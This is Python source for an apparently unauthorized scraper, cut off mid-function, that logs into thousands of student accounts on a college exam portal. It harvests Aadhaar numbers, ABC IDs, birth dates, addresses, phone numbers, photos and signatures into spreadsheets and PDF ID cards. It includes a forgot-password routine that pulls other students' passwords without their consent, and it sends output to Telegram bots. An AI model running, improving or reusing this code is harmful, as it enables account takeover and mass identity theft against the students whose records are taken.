#!/usr/bin/env python3
import sys as _sy, os as _os
_sy.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
import botstats as _st
"""
====================================================
  DPV FULL PIPELINE v8.4 — D.P. Vipra College
  exam.dpvexam.in
====================================================
  v7.0 FIXES:
  1. Duplicate credentials remove
  2. 10th/12th percent, board, course — multiple
     patterns se nikalo (table + input + text)
  3. Photo/Sign — 4 tarike se dhundho
  4. Duplicate CSV rows remove
  5. Time per student dikhao
  6. Excel mein photo+sign properly insert

  v7.1: Sirf DPV24 aur DPV25 batch process honge

  v8.0: Credentials file "credentials_clean.txt", DPV01-23 &
        DPV26-30 batch probing, Result/Marksheet scraping, PDF (3/page)

  v8.1: View Result link click ki jagah seedha URL navigate

  v8.2: [UPDATE] wale students ke liye bhi pehle MHTML download/verify
        karo (pehle seedha parsing try hoti thi, files na hone par
        sab khaali aata tha)

  v8.3 BUG FIXES:
  1. Content-Location header ka naam galat tha — Photo/Sign kabhi
     detect nahi hote the. FIX + size-based fallback add kiya.
  2. Dashboard load hone ke liye sirf 2s wait tha — 30s explicit wait
     + retry add kiya.
  3. parse_result() galat table-order assume kar raha tha — ab exact
     real HTML structure match karta hai.
  4. domicile_state field ka asli naam "domicile_state_id" hai.

  v8.4 BUG FIXES (real MHTML + real screenshots se verify karke):
  1. PHOTO = COLLEGE LOGO wala bug: extract_images() pehle keyword-
     match + size-based guess kar raha tha, jisse "logo.png" (jo
     size mein student photo jaisa hi ~10KB ka hota hai) galti se
     PHOTO ban jaata tha. Ab sabse pehle EXACT URL path match hota
     hai — sirf ".../uploads/photos/..." wali image PHOTO banegi
     aur sirf ".../uploads/signs/..." wali image SIGN banegi.
     logo.png ya cassets/img/ wagera KABHI match nahi karenge, chahe
     unka size kuch bhi ho. Purana keyword/size-fallback tarika sirf
     backup ke roop mein reh gaya hai (agar kabhi path-pattern hi na
     mile to).
  2. Result-link wait: bahut slow network (jaisa 0.19 KB/s dekha gaya
     screenshot mein) ke liye wait 30s se badha kar 120s (5s poll)
     kar diya, taaki "Result link nahi mila" false-negative na aaye.
  3. PDF ab sirf pipeline ke bilkul end mein nahi, balki HAR STUDENT
     process hone ke baad turant (CSV/Excel ki tarah) update hota
     hai — isliye thodे se test students (1-2) ke saath bhi turant
     PDF ban jayega, poora 3139-student batch khatam hone ka wait
     nahi karna padega.
  4. NOTE (README mein bhi neeche likha hai): Termux Pillow WEBP
     bina "libwebp" ke silently fail ho sakta hai. Isliye niche
     README section mein install command diya gaya hai jo pehle
     libwebp install karta hai, fir Pillow.

  v9.0 — dpv1.py / newdpvipra.py / dpvipra.p ki BEST cheezein
  isi file me merge (base yahi dpvcollage.py raha, purana
  forgot-password system bilkul waisa hi rakha gaya hai):
  1. SPEED: DriverManager class add — ab poore run me SIRF EK
     Chromium browser reuse hota hai (pehle har student ke liye
     naya browser launch hota tha, ~10-20s/student bachta hai).
     Driver crash ho jaaye to auto-restart, aur 150 students ke
     baad preventive restart (RAM build-up na ho mobile par).
  2. SPEED: blind time.sleep() ki jagah wait_dom_ready() /
     wait_images_loaded() — asli page-ready condition ka wait.
  3. BUG FIX (O(n^2) slowdown): process_one_student() har student
     ke baad PURI Excel + PDF (sab students ke saath) dobara
     generate kar raha tha — 3000+ students ke liye ye sabसे bada
     slowdown tha. Ab sirf CSV (halka) turant update hota hai;
     Excel/PDF har SAVE_EVERY (25) students ke baad + run ke
     aakhir me banti hai.
  4. SMART ORDER: student_is_complete() check — jo students pehle
     se (mhtml+photo+sign+result+education sab) poore hain unhe
     PEHLE skip/last-verify kiya jaata hai, adhure/naye students
     pehle process hote hain.
  5. FORGOT-PASSWORD TOGGLE: step1_find_new_credentials() aur
     probe_other_batches() function JAISE THE WAISE HI hain
     (chhue nahi gaye), bas ab unhe chalana hai ya nahi ye
     USE_FORGOT_PASSWORD_PROBE = True/False se control hota hai.
  6. TIME TRACKING: ab second/minute/hour teeno me dikhta hai
     (pehle sirf seconds-based fmt_time tha).
  7. 3-TRY + LAST PASS: har student 3 baar try hota hai; teeno
     baar fail ho to turant skip nahi, ek "last pass" list me
     chala jaata hai aur poori list khatam hone ke baad unka ek
     final attempt hota hai.
  8. 2 Telegram bot-token slot reserve (future 10-bot/24x7 Oracle
     setup ke liye) — optional pipeline-summary message bhejne
     ke liye use honge, agar token diya gaya ho.

  v8.6 BUG FIX (asli root-cause — Result/Marks hamesha "-" wala bug):
  1. get_first_result_url(): Live driver.page_source mein dashboard
     ka "View Result" href RELATIVE path hota hai (jaise
     "../student/print/view_marksheet.php?uid=...&ecode=..."),
     ABSOLUTE URL nahi. Purana regex sirf absolute "https://
     exam.dpvexam.in/..." wala format dhundhta tha, isliye kabhi
     match hi nahi hota tha -> result_url hamesha None -> CSV/Excel/
     PDF mein "Sem. Obtained Marks: -" aur "Result: -" aata tha.
     Ab regex domain-agnostic hai aur urljoin() se relative path ko
     current page URL ke against resolve karke hamesha sahi absolute
     URL banaya jaata hai. (parse_result() aur MHTML-reading logic
     already sahi the — unhe chhua nahi gaya hai.)
====================================================
"""
import os, re, csv, time, email, io
import common.tgshim  # noqa
from pathlib import Path

# ====================================================
# SETTINGS
# ====================================================
AADHAR           = os.environ.get("AADHAR_SECRET", "")
ABC_ID           = os.environ.get("ABC_ID_SECRET", "")
CREDENTIALS_FILE = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/credentials_clean.txt"
MHTML_FOLDER     = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/mhtml_files"
OUTPUT_CSV       = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/students_data.csv"
OUTPUT_EXCEL     = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/students_data.xlsx"
OUTPUT_PDF       = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/students_id_cards.pdf"
PHOTOS_DIR       = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/student_photos"
SIGNS_DIR        = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/student_signs"
LOG_FILE         = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/extract_log.txt"
CHROMIUM_BIN = (__import__("shutil").which("google-chrome") or __import__("shutil").which("chromium-browser") or __import__("shutil").which("chromium"))
CHROMEDRIVER = (__import__("shutil").which("chromedriver") or "/usr/local/share/chromedriver-linux64/chromedriver")
LOGIN_URL        = "https://exam.dpvexam.in/auth/studentlogin.php"
LOGOUT_URL       = "https://exam.dpvexam.in/auth/studentlogout.php"

# v9.0: forgot-password batch-probe (doosre students ke accounts ko unke
# authorization ke bina dhundhne wala) function CODE ME WAISE HI HAI jaise
# tha -- bas ye flag decide karta hai ki wo chalega ya nahi.
# True karoge to hi step1_find_new_credentials()/probe_other_batches() chalenge.
USE_FORGOT_PASSWORD_PROBE = False

SAVE_EVERY = 25   # v9.0: itne students ke baad hi Excel/PDF regenerate honge (CSV har baar hota hai)
MAX_STUDENT_TRIES = 5

# ---------------------------------------------------------------
# MULTI-BOT SLOTS (future 10-bot / 24x7 Oracle setup ke liye jagah) --
# optional hai: agar token diya to pipeline-summary Telegram par jaata hai.
# ---------------------------------------------------------------
_tgf = (__import__("os").environ.get("DATA_DIR") or "/data/data/com.termux/files/home/storage/shared/Download") + "/bot_token.txt"
BOT_TOKEN  = __import__("os").environ.get("DPV_BOT_TOKEN", "") or (open(_tgf).read().strip() if os.path.exists(_tgf) else "")
CHANNEL_ID = "-1003928893886"

import sys as _s2
_s2.path.insert(0, __import__("os").path.dirname(__import__("os").path.abspath(__file__)))
from rotator import Rotator as _R2
DROT = _R2(5)
DB_BOT_TOKEN  = os.environ.get("DB_BOT_TOKEN", "")
OWNER_CHAT_ID = os.environ.get("OWNER_CHAT_ID", "")
DB_API        = f"https://api.telegram.org/bot{DB_BOT_TOKEN}"

def db_notify(text):
    """Text status/progress/error -- CHANNEL par nahi (channel sirf files
    paata hai). Apne bot ko DM hota hai, aur ek copy DB/owner bot ko bhi
    (consolidated feed)."""
    import requests
    if BOT_TOKEN and OWNER_CHAT_ID:
        try:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                          data={"chat_id": OWNER_CHAT_ID, "text": text[:4000]}, timeout=20)
        except Exception:
            pass
    if DB_BOT_TOKEN and OWNER_CHAT_ID:
        try:
            requests.post(f"{DB_API}/sendMessage",
                          data={"chat_id": OWNER_CHAT_ID, "text": text[:4000]}, timeout=20)
        except Exception:
            pass

def dpv_student_msg(text):
    _st.ev("dpvcollage", text, "file")
    db_notify(text)

def tg_notify(text):
    """Best-effort pipeline summary -- channel ki jagah DB/owner bot ko."""
    db_notify(text)

# ====================================================
# TIME TRACKING (sec / min / hour) -- v9.0
# ====================================================
def fmt_duration(seconds):
    seconds = max(0, seconds)
    return f"{seconds:.1f}s / {seconds/60:.2f}min / {seconds/3600:.3f}hr"

# ====================================================
# CHROME HELPER (v9.0: dpv1.py ke speed flags + eager load merge kiye)
# ====================================================
def make_driver():
    from selenium import webdriver
    from selenium.webdriver.chrome.service import Service
    options = webdriver.ChromeOptions()
    options.binary_location = CHROMIUM_BIN
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--headless=new")
    # --- v9.0 speed options (images jaan-bujh kar ENABLE hain -- personal
    #     profile/education page ke photo+sign preview MHTML snapshot me
    #     capture hone chahiye) ---
    options.add_argument("--disable-gpu")
    options.add_argument("--disable-extensions")
    options.add_argument("--disable-background-networking")
    options.add_argument("--disable-background-timer-throttling")
    options.add_argument("--disable-renderer-backgrounding")
    options.add_argument("--disable-default-apps")
    options.add_argument("--disable-sync")
    options.add_argument("--metrics-recording-only")
    options.add_argument("--mute-audio")
    options.add_argument("--no-first-run")
    options.add_argument("--window-size=1024,900")
    options.page_load_strategy = "eager"   # DOM interactive hote hi driver.get() return
    return webdriver.Chrome(service=Service(CHROMEDRIVER), options=options)


# ====================================================
# DRIVER MANAGER (v9.0, dpv1.py se) — 1 hi browser poore run me reuse,
# crash detect + auto-restart, periodic preventive restart
# ====================================================
class DriverManager:
    RESTART_EVERY = 150

    def __init__(self):
        self.driver = None
        self.count = 0
        self.start()

    def start(self):
        self.driver = make_driver()
        self.count = 0

    def restart(self):
        try:
            if self.driver:
                self.driver.quit()
        except Exception:
            pass
        self.start()

    def is_alive(self):
        try:
            _ = self.driver.current_url
            return True
        except Exception:
            return False

    def get(self):
        self.count += 1
        if self.count % self.RESTART_EVERY == 0:
            print("    [INFO] Preventive driver restart (memory ke liye)...")
            self.restart()
        elif not self.is_alive():
            print("    [WARN] Driver dead mila, restart kar rahe hain...")
            self.restart()
        return self.driver

    def quit(self):
        try:
            if self.driver:
                self.driver.quit()
        except Exception:
            pass


# ====================================================
# WAIT HELPERS (v9.0, dpv1.py se) — blind time.sleep() ki jagah
# asli page-ready condition ka wait
# ====================================================
def wait_dom_ready(driver, timeout=10):
    from selenium.webdriver.support.ui import WebDriverWait
    try:
        WebDriverWait(driver, timeout).until(
            lambda d: d.execute_script("return document.readyState") == "complete")
    except Exception:
        pass

def wait_images_loaded(driver, timeout=15):
    """Personal profile / education page ke <img> (photo, sign preview)
    poori tarah load hone ka wait -- MHTML snapshot lene se pehle zaroori."""
    from selenium.webdriver.support.ui import WebDriverWait
    try:
        WebDriverWait(driver, timeout).until(
            lambda d: d.execute_script(
                "return Array.from(document.images).every(img => img.complete);"))
    except Exception:
        pass

# ====================================================
# FIX 1 — DUPLICATE CREDENTIALS REMOVE
# ====================================================
def fix_duplicate_credentials():
    if not os.path.exists(CREDENTIALS_FILE):
        return
    seen = {}
    lines_keep = []
    header_lines = []
    in_header = True
    # Option A: normal UTF-8 read. Option B: file corrupt/garbage (galat
    # decrypt key se bani) nikla to UnicodeDecodeError pakdo, file delete
    # karke "credentials nahi mili" wale fresh-start path par chale jao
    # (crash ki jagah safe skip).
    try:
        with open(CREDENTIALS_FILE, 'r', encoding='utf-8') as f:
            raw_lines = f.readlines()
    except UnicodeDecodeError:
        print("  [WARN] credentials_clean.txt corrupt/garbage hai (galat decrypt key) -- delete karke fresh start.")
        try:
            os.remove(CREDENTIALS_FILE)
        except Exception:
            pass
        return
    for line in raw_lines:
        m = re.match(r'^\s*\d+\s+(\S+)\s+(\S+)', line)
        if m:
            in_header = False
            uid, pwd = m.group(1), m.group(2)
            if uid not in seen:
                seen[uid] = pwd
                lines_keep.append((uid, pwd))
        else:
            if in_header:
                header_lines.append(line)
    with open(CREDENTIALS_FILE, 'w') as f:
        for h in header_lines:
            f.write(h)
        for i, (uid, pwd) in enumerate(lines_keep, 1):
            f.write(f"{i:<6}{uid:<30}{pwd}\n")
    print(f"  Credentials fixed: {len(lines_keep)} unique accounts")

# ====================================================
# CREDENTIALS FILE HELPERS
# ====================================================
def ensure_credentials_header():
    if not os.path.exists(CREDENTIALS_FILE) or os.path.getsize(CREDENTIALS_FILE) == 0:
        with open(CREDENTIALS_FILE, 'w') as f:
            f.write("=" * 50 + "\n  EXTRACTED CREDENTIALS\n" + "=" * 50 + "\n\n")
            f.write(f"{'NO.':<6}{'USER ID':<30}{'PASSWORD'}\n" + "-" * 60 + "\n")

def get_already_saved_uids():
    already = set()
    if os.path.exists(CREDENTIALS_FILE):
        with open(CREDENTIALS_FILE, 'r') as f:
            for line in f:
                m = re.match(r'^\s*\d+\s+(\S+)\s+(\S+)', line)
                if m:
                    already.add(m.group(1))
    return already

def save_credential(uid, pwd, counter):
    with open(CREDENTIALS_FILE, 'a') as f:
        f.write(f"{counter:<6}{uid:<30}{pwd}\n")

# ====================================================
# FORGOT-PASSWORD LOOKUP (reusable helper)
# ====================================================
def attempt_forgot_password(driver, wait, userid):
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support import expected_conditions as EC
    try:
        driver.get(LOGIN_URL)
        wait.until(EC.presence_of_element_located((By.LINK_TEXT, "Forgot User-Id and Password")))
        driver.find_element(By.LINK_TEXT, "Forgot User-Id and Password").click()
        wait.until(EC.presence_of_element_located((By.NAME, "userid")))
        driver.find_element(By.NAME, "userid").clear()
        driver.find_element(By.NAME, "userid").send_keys(userid)
        driver.find_element(By.NAME, "aadharid").clear()
        driver.find_element(By.NAME, "aadharid").send_keys(AADHAR)
        driver.find_element(By.NAME, "abcid").clear()
        driver.find_element(By.NAME, "abcid").send_keys(ABC_ID)
        driver.find_element(By.XPATH, "//button[contains(text(),'Search Details')]").click()
        time.sleep(2)
        txt = driver.find_element(By.TAG_NAME, "body").text
        m = re.search(r'Your User ID is (\S+) and Password is (\S+)\.', txt)
        if m:
            return m.group(1), m.group(2)
        return None
    except Exception as e:
        print(f"    [WARN] Lookup fail {userid}: {e}")
        return None

# ====================================================
# DASHBOARD -> VIEW RESULT (pehli/latest row) URL HELPER
# ====================================================
def get_first_result_url(driver):
    """
    Dashboard page-source mein se pehli row (SN=1, latest result) ka
    view_marksheet.php link nikalta hai.

    v8.6 FIX (asli root-cause): live driver.page_source mein ye href
    ABSOLUTE URL ("https://exam.dpvexam.in/...") ke roop mein NAHI
    aata — server ise RELATIVE path ke roop mein bhejta hai, jaise:
        href="../student/print/view_marksheet.php?uid=...&ecode=..."
    Purana regex sirf absolute "https://exam.dpvexam.in/..." wala
    format dhundhta tha, isliye relative href kabhi match hi nahi
    hota tha -> result_url hamesha None -> Result/Marks hamesha "-".
    (Manually browser se "save page" karne par hi ye absolute ban
    jaata hai, isliye pehle test karte waqt ye bug pakड़ में nahi aaya.)

    Ab regex domain-agnostic hai (sirf "view_marksheet.php?uid=..."
    match karta hai, chahe href relative ho ya absolute), aur
    urljoin() se use current page URL ke against resolve karke
    hamesha sahi absolute URL banaya jata hai.

    Return values:
      - URL string  -> link mil gaya
      - 'NO_RESULT_PUBLISHED' -> result table hai lekin usme koi row
         nahi (normal/valid case, bug nahi)
      - None -> kuch samajh nahi aaya
    """
    try:
        html = driver.page_source
        m = re.search(
            r'href="([^"]*view_marksheet\.php\?uid=[^"]+)"',
            html
        )
        if m:
            from urllib.parse import urljoin
            href = m.group(1).replace('&amp;', '&')
            return urljoin(driver.current_url, href)
        if re.search(r'Result\s+[\w\s]*Exam\s+\d{4}', html, re.I):
            tbody_m = re.search(r'<tbody>(.*?)</tbody>', html, re.I | re.S)
            if tbody_m and '<tr' not in tbody_m.group(1):
                return 'NO_RESULT_PUBLISHED'
        return None
    except Exception:
        return None

# ====================================================
# v8.4 FIX — RESULT TABLE WAIT (slow-network ke liye lamba poll)
# ====================================================
def wait_for_result_table(driver, max_wait=120, poll=4):
    """
    v8.4: Bahut slow network (jaisa 0.19 KB/s screenshot mein dikha)
    ke liye lamba poll loop — max 120s tak, har 4s mein check karta
    hai (v9.0: 5s se 4s -- thoda jaldi detect). Link jaise hi mil
    jaaye turant return kar deta hai (poora wait nahi karna padta,
    isliye fast network par ye bilkul fast hi rehta hai).
    """
    elapsed = 0
    while elapsed < max_wait:
        try:
            if 'view_marksheet.php' in driver.page_source:
                return True
        except Exception:
            pass
        time.sleep(poll)
        elapsed += poll
    return False

# ====================================================
# MHTML DOWNLOAD — 1 STUDENT (profile + education + result)
# v9.0: driver ab PARAMETER hai (DriverManager se reuse hota hai) --
# pehle har student ke liye yahin naya browser bana/band hota tha,
# jo sabse bada speed-loss tha. Caller (main loop / step1 / probe)
# apna driver khud manage karta hai, ye function use sirf USE karta
# hai, band NAHI karta.
# ====================================================
def download_mhtml_one(driver, userid, password):
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    os.makedirs(MHTML_FOLDER, exist_ok=True)
    pp = os.path.join(MHTML_FOLDER, f"{userid}_personal_profile.mhtml")
    pe = os.path.join(MHTML_FOLDER, f"{userid}_previous_education.mhtml")
    rf = os.path.join(MHTML_FOLDER, f"{userid}_result.mhtml")
    if os.path.exists(pp) and os.path.exists(pe) and os.path.exists(rf):
        print(f"    [SKIP] MHTML already hai: {userid}")
        return True
    wait = WebDriverWait(driver, 20)
    try:
        driver.get(LOGIN_URL)
        wait.until(EC.presence_of_element_located((By.NAME, "userid")))
        driver.find_element(By.NAME, "userid").clear()
        driver.find_element(By.NAME, "userid").send_keys(userid)
        driver.find_element(By.NAME, "password").clear()
        driver.find_element(By.NAME, "password").send_keys(password)
        driver.find_element(By.XPATH, "//button[@type='submit']").click()
        wait.until(EC.url_contains("dashboard"))

        # --- Dashboard se pehli/latest row ka view_marksheet.php URL nikaal
        #     kar seedha navigate karo ---
        # v9.0 (dpv1.py se): attempts 3 -> 2 (speed) kyunki har attempt
        # khud hi 120s tak lamba poll (wait_for_result_table) karta hai --
        # 2 attempt bhi kaafi reliable hain aur O(n) time kam lagta hai.
        if not os.path.exists(rf):
            try:
                result_url = None
                for attempt in range(1, 3):
                    driver.get("https://exam.dpvexam.in/student/dashboard.php")
                    got_table = wait_for_result_table(driver, max_wait=60, poll=4)
                    wait_dom_ready(driver, timeout=8)   # v9.0: blind sleep(1) -> real wait
                    result_url = get_first_result_url(driver)
                    src_len = len(driver.page_source or "")
                    print(f"    [DEBUG] {userid} result-attempt {attempt}/2: "
                          f"table_wait_ok={got_table} page_source_len={src_len} "
                          f"result_url={'FOUND' if (result_url and result_url != 'NO_RESULT_PUBLISHED') else result_url}")
                    if result_url:
                        break
                    time.sleep(2)

                if result_url == 'NO_RESULT_PUBLISHED':
                    print(f"    [INFO] {userid}: Result abhi published nahi hai — normal hai, skip.")
                elif result_url:
                    driver.get(result_url)
                    try:
                        WebDriverWait(driver, 60).until(
                            lambda d: 'OBTAINED' in d.page_source or 'MAXIMUM' in d.page_source
                        )
                    except Exception:
                        pass
                    wait_dom_ready(driver, timeout=8)
                    r = driver.execute_cdp_cmd("Page.captureSnapshot", {})
                    with open(rf, "w", encoding="utf-8") as f:
                        f.write(r["data"])
                    print(f"    Saved: {userid}_result.mhtml")
                else:
                    print(f"    [WARN] Result link (view_marksheet.php) nahi mila: {userid} — 2 attempts ke baad bhi nahi. Upar ke [DEBUG] lines dekho.")
            except Exception as e:
                print(f"    [WARN] Result capture fail {userid}: {e}")

        driver.get("https://exam.dpvexam.in/student/personal_profile.php")
        wait.until(EC.url_contains("personal_profile"))
        wait_images_loaded(driver, timeout=12)   # v9.0: photo/sign preview load wait (sleep(2) se zyada reliable + fast)
        r = driver.execute_cdp_cmd("Page.captureSnapshot", {})
        with open(pp, "w", encoding="utf-8") as f:
            f.write(r["data"])
        print(f"    Saved: {userid}_personal_profile.mhtml")

        driver.get("https://exam.dpvexam.in/student/previous_education.php")
        wait.until(EC.url_contains("previous_education"))
        wait_dom_ready(driver, timeout=8)   # is page par usually images nahi, DOM-ready kaafi hai
        r = driver.execute_cdp_cmd("Page.captureSnapshot", {})
        with open(pe, "w", encoding="utf-8") as f:
            f.write(r["data"])
        print(f"    Saved: {userid}_previous_education.mhtml")

        driver.get(LOGOUT_URL)
        wait_dom_ready(driver, timeout=5)
        return True
    except Exception as e:
        try:
            _cu = driver.current_url
        except Exception:
            _cu = "?"
        try:
            import traceback as _tb
            _fr = [x for x in _tb.extract_tb(e.__traceback__) if x.filename.endswith("dpvcollage.py")]
            _ln = _fr[-1].lineno if _fr else "?"
        except Exception:
            _ln = "?"
        print(f"    [ERROR] MHTML {userid}: {type(e).__name__} @ dpvcollage:{_ln} url={_cu} | {str(e)[:100]}")
        return False
    # v9.0: driver.quit() yahan jaan-bujh kar NAHI hai -- DriverManager
    # (ya step1/probe ka apna driver) poore loop ke liye ise reuse karta hai.

# ====================================================
# HTML PARSE HELPERS
# ====================================================
def clean(text):
    if not text:
        return ""
    text = re.sub(r'\s+', ' ', str(text)).strip()
    return (text.replace('&amp;', '&').replace('&nbsp;', ' ')
                .replace('&lt;', '<').replace('&gt;', '>'))

def get_input(html, name):
    m = re.search(rf'name=["\']({name})["\'][^>]*value=["\']([^"\']*)["\']', html, re.I)
    if m:
        return clean(m.group(2))
    m = re.search(rf'value=["\']([^"\']*)["\'][^>]*name=["\']({name})["\']', html, re.I)
    if m:
        return clean(m.group(1))
    return ""

def get_select(html, name):
    m = re.search(rf'name=["\']({name})["\'][^>]*>(.*?)</select>', html, re.I | re.DOTALL)
    if not m:
        return ""
    opt = re.search(r'<option[^>]+selected[^>]*>\s*([^<]+)', m.group(2), re.I)
    return clean(opt.group(1)) if opt else ""

def get_textarea(html, name):
    m = re.search(rf'name=["\']({name})["\'][^>]*>(.*?)</textarea>', html, re.I | re.DOTALL)
    return clean(m.group(2)) if m else ""

def td_text(html):
    """
    v8.5 FIX: Agar cell ke andar <select> dropdown hai, to pehle jaisa
    "sab options ka text jod do" wala tarika GALAT tha — isse
    "Select 2026 2025 2024 2023..." jaisi garbage ban rahi thi jo PDF
    mein overlap kar rahi thi. Ab sirf selected option ka text liya
    jaata hai; agar koi selected na mile to khaali chodo (garbage se
    behtar khaali).
    """
    sel_m = re.search(r'<select[^>]*>(.*?)</select>', html, re.I | re.S)
    if sel_m:
        opt_m = re.search(r'<option[^>]*\bselected\b[^>]*>\s*([^<]*)', sel_m.group(1), re.I)
        if opt_m:
            return clean(opt_m.group(1))
        return ""
    return clean(re.sub(r'<[^>]+>', '', html))

def parse_address(addr_raw):
    addr = clean(addr_raw)
    if not addr or addr == "NA":
        return addr, "", ""
    parts = [p.strip() for p in addr.split(',')]
    mobile, pincode, main_parts = "", "", parts[:]
    if parts and re.match(r'^\d{10}$', parts[-1]):
        mobile, main_parts = parts[-1], parts[:-1]
    if main_parts and re.match(r'^\d{6}$', main_parts[-1]):
        pincode, main_parts = main_parts[-1], main_parts[:-1]
    return ', '.join(p for p in main_parts if p), pincode, mobile

# ====================================================
# FIX 2 — PARSE PROFILE (multiple patterns)
# ====================================================
def parse_profile(html, stem):
    d = {}
    m = re.search(r'Welcome,\s+(.*?)\s*\(([A-Z0-9]+)\)', html)
    d['full_name'] = clean(m.group(1)) if m else ""
    d['user_id'] = m.group(2).strip() if m else stem
    e = re.search(r'Enrollment No\.?\s*:?\s*<b>([A-Z0-9]+)</b>', html, re.I)
    if not e:
        e = re.search(r'Enrollment\s*No\.?\s*[:\-]\s*([A-Z0-9]+)', html, re.I)
    d['enrollment_no'] = e.group(1) if e else ""
    r = re.search(r'Roll No\.?\s*:?\s*<b>([0-9]+)</b>', html, re.I)
    if not r:
        r = re.search(r'Roll\s*No\.?\s*[:\-]\s*([0-9]+)', html, re.I)
    d['roll_no'] = r.group(1) if r else ""
    d['aadhar'] = get_input(html, 'aadhar_number')
    d['abc_id'] = get_input(html, 'abc_id')
    d['father_name'] = get_input(html, 'father_name')
    d['mother_name'] = get_input(html, 'mother_name')
    d['dob'] = get_input(html, 'dob')
    d['mobile'] = get_input(html, 'mobile')
    d['email'] = get_input(html, 'email')
    d['nationality'] = get_input(html, 'nationality')
    d['disability_details'] = get_input(html, 'physical_disability_details')
    d['salutation'] = get_select(html, 'salutation')
    d['gender'] = get_select(html, 'gender')
    d['marital_status'] = get_select(html, 'marital_status')
    d['medium'] = get_select(html, 'medium')
    d['domicile_state'] = get_select(html, 'domicile_state_id')
    d['is_minority'] = get_select(html, 'is_minority')
    d['religion'] = get_select(html, 'religion')
    d['category'] = get_select(html, 'category_id')
    d['physically_handicapped'] = get_select(html, 'is_physically_handicapped')
    d['corr_address'] = get_textarea(html, 'corr_address')
    d['corr_pincode'] = get_input(html, 'corr_pincode')
    perm_raw = get_textarea(html, 'perm_address')
    fa, pp, pm = parse_address(perm_raw)
    d['perm_address'] = fa if fa else perm_raw
    d['perm_address_full'] = ', '.join(p for p in [fa, pp, pm] if p and p != 'NA')
    d['perm_pincode'] = pp or get_input(html, 'perm_pincode')
    d['perm_mobile'] = pm
    course = ""
    for pat in [
        r'Enrolled\s*Program[\s\S]{0,150}?value=["\']([^"\']+)["\']',
        r'Enrolled\s*Program[^<]*</[^>]+>\s*<[^>]+>\s*([^<]+)',
        r'Programme[^<]*</[^>]+>\s*<[^>]+>\s*([^<]+)',
        r'<td[^>]*>\s*Enrolled Program\s*</td>\s*<td[^>]*>([^<]+)',
        r'program_name["\'][^>]*value=["\']([^"\']+)',
        r'program_id["\'][^>]*value=["\']([^"\']+)',
        r'Course\s*[:\-]\s*([^\n<]+)',
    ]:
        pm2 = re.search(pat, html, re.I)
        if pm2:
            course = clean(pm2.group(1))
            if course and len(course) > 2:
                break
    d['course'] = course
    st = re.search(r'(Submitted\s*&amp;\s*Locked|Submitted\s*&\s*Locked|Submitted|Pending|Not Submitted)', html, re.I)
    d['app_status'] = clean(st.group(1).replace('&amp;', '&').replace('&', '&')) if st else ""
    return d

# ====================================================
# FIX 2 — PARSE EDUCATION (multiple patterns)
# ====================================================
def parse_education(html, stem):
    d = {'user_id': stem, '10th_exam': '10th', '12th_exam': '12th'}
    m = re.search(r'Welcome,\s+(.*?)\s*\(([A-Z0-9]+)\)', html)
    if m:
        d['user_id'] = m.group(2).strip()
    for p, pre in [('hs', '10th'), ('hss', '12th')]:
        d[f'{pre}_board'] = get_input(html, f'{p}_board')
        d[f'{pre}_roll'] = get_input(html, f'{p}_roll')
        d[f'{pre}_year'] = get_select(html, f'{p}_year') or get_input(html, f'{p}_year')
        d[f'{pre}_max'] = get_input(html, f'{p}_max_marks')
        d[f'{pre}_obtained'] = get_input(html, f'{p}_obtained')
        d[f'{pre}_percent'] = get_input(html, f'{p}_percent')
    table_m = re.search(r'<tbody>(.*?)</tbody>', html, re.DOTALL | re.I)
    if table_m:
        rows = re.findall(r'<tr[^>]*>(.*?)</tr>', table_m.group(1), re.DOTALL | re.I)
        for row in rows:
            cells = [td_text(c) for c in re.findall(r'<td[^>]*>(.*?)</td>', row, re.DOTALL)]
            if not cells:
                continue
            label = cells[0].strip().lower()
            if '10' in label or 'high school' in label or 'hslc' in label:
                pre = '10th'
            elif '12' in label or 'inter' in label or 'higher secondary' in label:
                pre = '12th'
            else:
                continue
            if len(cells) > 1 and not d.get(f'{pre}_board'):
                d[f'{pre}_board'] = cells[1]
            if len(cells) > 2 and not d.get(f'{pre}_roll'):
                d[f'{pre}_roll'] = cells[2]
            if len(cells) > 3 and not d.get(f'{pre}_year'):
                d[f'{pre}_year'] = cells[3]
            if len(cells) > 4 and not d.get(f'{pre}_obtained'):
                d[f'{pre}_obtained'] = cells[4]
            if len(cells) > 5 and not d.get(f'{pre}_max'):
                d[f'{pre}_max'] = cells[5]
            if len(cells) > 6 and not d.get(f'{pre}_percent'):
                d[f'{pre}_percent'] = cells[6]
    for pre, keywords in [('10th', ['10th', 'X', 'High School', 'Matric']),
                           ('12th', ['12th', 'XII', 'Inter', 'Higher Secondary'])]:
        if not d.get(f'{pre}_percent'):
            for kw in keywords:
                pm3 = re.search(rf'{kw}[^%]*?(\d{{1,3}}\.\d{{1,2}})\s*%', html, re.I)
                if pm3:
                    d[f'{pre}_percent'] = pm3.group(1) + "%"
                    break
        if not d.get(f'{pre}_board'):
            for kw in keywords:
                pm3 = re.search(rf'{kw}.*?Board\s*[:\-]?\s*([A-Z][^\n<,]{{3,40}})', html, re.I)
                if pm3:
                    d[f'{pre}_board'] = clean(pm3.group(1))
                    break
    for key in list(d.keys()):
        if d[key] in ('-', '--', 'N/A', 'NA', 'none', 'None'):
            d[key] = ""
    return d

# ====================================================
# PARSE RESULT (Total Obtained Marks + Result Status)
# ====================================================
def parse_result(html):
    d = {'total_obtained_marks': '', 'result_status': ''}
    try:
        m = re.search(
            r'MAXIMUM\s*</th>.*?OBTAINED\s*</th>.*?SGPA\s*</th>.*?</tr>\s*<tr>\s*'
